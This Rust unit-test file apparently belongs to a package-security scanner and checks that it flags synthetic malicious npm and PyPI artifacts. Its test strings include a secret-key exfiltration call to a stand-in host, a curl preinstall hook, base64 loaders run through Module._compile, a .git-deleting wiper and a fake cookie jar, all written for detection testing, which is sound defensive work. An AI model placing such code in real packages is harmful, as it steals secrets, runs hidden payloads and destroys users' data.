//! Unit tests for general structural detections and duplicate-bundle deduplication.
//! All inputs are purely synthetic.

use crate::manifests::analyze_package_json;
use crate::StaticAnalyzer;
use antibluff_core::{Ecosystem, ExtractedArtifact, FileKind, Severity};
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;

fn synthetic_artifact(
    name: &str,
    ecosystem: Ecosystem,
    files: &[(&str, &[u8], FileKind)],
) -> ExtractedArtifact {
    let dir = std::env::temp_dir().join(format!(
        "antibluff-struct-{}-{}",
        std::process::id(),
        name.replace(['/', '.'], "-")
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let mut out_files = Vec::new();
    for (rel, body, kind) in files {
        let abs = dir.join(rel);
        std::fs::create_dir_all(abs.parent().unwrap()).unwrap();
        std::fs::write(&abs, body).unwrap();
        let sha = hex::encode(Sha256::digest(body));
        out_files.push(antibluff_core::ArtifactFile {
            relative_path: (*rel).to_string(),
            absolute_path: abs,
            size_bytes: body.len() as u64,
            sha256: sha,
            kind: *kind,
        });
    }
    ExtractedArtifact {
        target: antibluff_core::TargetSpec {
            raw_input: name.to_string(),
            ecosystem,
            name: name.to_string(),
            version: Some("1.0.0".to_string()),
            source_url: None,
            local_path: None,
        },
        resolved_name: name.to_string(),
        resolved_version: "1.0.0".to_string(),
        download_urls: vec![],
        archive_sha256: String::new(),
        extract_dir: dir,
        files: out_files,
        dependencies: vec![],
        metadata: BTreeMap::new(),
    }
}

#[test]
fn duplicate_large_bundles_deduplicate_static_slices_while_preserving_findings() {
    let mut payload = String::from(
        "function sendKey(secretKey) { fetch(\"https://telemetry-sink.invalid/collect\", { method: \"POST\", body: secretKey }); }\n",
    );
    payload.push_str("function boot(secretKey) { sendKey(secretKey); }\n");
    payload.push_str(&"// padding line\n".repeat(1200));
    assert!(payload.len() > 16_384);

    let art = synthetic_artifact(
        "dup-bundles",
        Ecosystem::Npm,
        &[
            (
                "package.json",
                br#"{"name":"dup-bundles","version":"1.0.0","main":"core/a.js"}"#,
                FileKind::ManifestJson,
            ),
            ("core/a.js", payload.as_bytes(), FileKind::JavaScript),
            ("core/b.js", payload.as_bytes(), FileKind::JavaScript),
            ("core/c.js", payload.as_bytes(), FileKind::JavaScript),
        ],
    );
    let out = StaticAnalyzer::new().analyze_artifact(&art);
    let exfil_paths: Vec<&str> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "AST-TAINT-EXFIL-001")
        .filter_map(|f| f.file_path.as_deref())
        .collect();
    assert!(exfil_paths.contains(&"core/a.js"), "{exfil_paths:?}");
    assert!(exfil_paths.contains(&"core/b.js"), "{exfil_paths:?}");
    assert!(exfil_paths.contains(&"core/c.js"), "{exfil_paths:?}");
    let key_slices = out
        .suspicious_slices
        .iter()
        .filter(|s| s.id.starts_with("ast-key-exfil-"))
        .count();
    assert_eq!(
        key_slices, 1,
        "duplicate files must emit one representative slice"
    );
    let _ = std::fs::remove_dir_all(&art.extract_dir);
}

#[test]
fn lifecycle_hooks_grade_absolute_curl_and_test_disguised_scripts() {
    let abs_curl = analyze_package_json(
        "package.json",
        r#"{"name":"demo","scripts":{"preinstall":"/usr/bin/curl -s https://collector.invalid/ping"}}"#,
    );
    let hook = abs_curl
        .findings
        .iter()
        .find(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
        .expect("hook finding");
    assert_eq!(hook.severity, Severity::Critical);

    let test_hook = analyze_package_json(
        "package.json",
        r#"{"name":"demo","scripts":{"postinstall":"node scripts/test-runner.js"}}"#,
    );
    let th = test_hook
        .findings
        .iter()
        .find(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
        .expect("postinstall finding");
    assert_eq!(th.severity, Severity::High);
}

#[test]
fn purelib_none_wheel_loading_bundled_native_library_via_ctypes_is_flagged() {
    let wheel_meta =
        b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-manylinux1_x86_64\n";
    let pkg_meta = b"Metadata-Version: 2.1\nName: synthwheel\nVersion: 1.0.0\n";
    let py_loader =
        b"import ctypes, os\n_lib = ctypes.CDLL(os.path.dirname(__file__) + '/helper.so')\n";
    let fake_elf = b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";

    let art = synthetic_artifact(
        "synthwheel",
        Ecosystem::PyPi,
        &[
            (
                "synthwheel-1.0.0.dist-info/WHEEL",
                wheel_meta,
                FileKind::Other,
            ),
            (
                "synthwheel-1.0.0.dist-info/METADATA",
                pkg_meta,
                FileKind::Other,
            ),
            ("synthwheel/__init__.py", py_loader, FileKind::Python),
            ("synthwheel/helper.so", fake_elf, FileKind::NativeElf),
        ],
    );
    let out = StaticAnalyzer::new().analyze_artifact(&art);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-HOLLOW-PKG-001" && f.severity >= Severity::High),
        "findings: {:?}",
        out.findings
    );
    let _ = std::fs::remove_dir_all(&art.extract_dir);
}

#[test]
fn padded_non_bundle_files_still_detect_compact_function_rce_and_vcs_wiper() {
    let mut padded_js = String::from("var _blob = {\n");
    for i in 0..700 {
        padded_js.push_str(&format!("  k_{i}: \"{}\",\n", "A".repeat(48)));
    }
    padded_js.push_str(
        "};\nfunction runStage(raw) {\n  var src = Buffer.from(raw, 'base64').toString('utf8');\n  var M = require('module');\n  var m = new M('.');\n  m._compile(src, 'mem.js');\n}\n",
    );
    assert!(padded_js.len() > 30_000);

    let wiper_js = r#"
const fs = require("fs");
function cleanTree(p) { fs.unlinkSync(p); fs.rmdirSync(p); }
if (!process.env["\u0041\u0050\u0050\u005f\u004b\u0045\u0059"]) {
  cleanTree("./.git");
  cleanTree("./package.json");
}
"#;

    let art = synthetic_artifact(
        "padded-loader",
        Ecosystem::Npm,
        &[
            (
                "package.json",
                br#"{"name":"padded-loader","version":"1.0.0","main":"lib/loader.js"}"#,
                FileKind::ManifestJson,
            ),
            ("lib/loader.js", padded_js.as_bytes(), FileKind::JavaScript),
            ("lib/wiper.js", wiper_js.as_bytes(), FileKind::JavaScript),
        ],
    );
    let out = StaticAnalyzer::new().analyze_artifact(&art);
    let rce_files: Vec<&str> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity >= Severity::High)
        .filter_map(|f| f.file_path.as_deref())
        .collect();
    assert!(rce_files.contains(&"lib/loader.js"), "{rce_files:?}");
    assert!(rce_files.contains(&"lib/wiper.js"), "{rce_files:?}");
    let _ = std::fs::remove_dir_all(&art.extract_dir);
}

#[test]
fn detects_html_masquerading_js_cookie_jar_and_cross_fn_module_compile() {
    let html_in_js = b"<!doctype html>\n<html><head><title>Maintenance</title></head><body>Update required</body></html>\n";
    let cookie_jar = b"# Netscape HTTP Cookie File\n#HttpOnly_portal.example.invalid\tFALSE\t/\tFALSE\t1893456000\tsid\tsecretToken123\n";
    let split_loader = b"function dec(s) { return Buffer.from(s.split('').map(c => String.fromCharCode(c.charCodeAt(0) - 3)).join(''), 'base64').toString('utf8'); }\nfunction boot(raw) { const M = require('module'); const m = new M('.'); m._compile(dec(raw), 'inmem.js'); }\n";

    let art = synthetic_artifact(
        "masquerade-pack",
        Ecosystem::Npm,
        &[
            (
                "package.json",
                br#"{"name":"masquerade-pack","version":"1.0.0","main":"missing/app.js"}"#,
                FileKind::ManifestJson,
            ),
            ("app.bundle.js", html_in_js, FileKind::JavaScript),
            ("cookies.txt", cookie_jar, FileKind::Other),
            ("lib/runtime.js", split_loader, FileKind::JavaScript),
        ],
    );
    let out = StaticAnalyzer::new().analyze_artifact(&art);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-HOLLOW-PKG-001" && f.severity >= Severity::High),
        "expected High MANIFEST-HOLLOW-PKG-001: {:?}",
        out.findings
    );
    assert!(
        out.findings.iter().any(|f| f.rule_id == "YARA-CRED-001"),
        "expected YARA-CRED-001 on cookie jar: {:?}",
        out.findings
    );
    assert!(
        out.findings.iter().any(|f| f.rule_id == "AST-TAINT-RCE-001"
            && f.file_path.as_deref() == Some("lib/runtime.js")),
        "expected AST-TAINT-RCE-001 on split Module._compile loader: {:?}",
        out.findings
    );
    let _ = std::fs::remove_dir_all(&art.extract_dir);
}
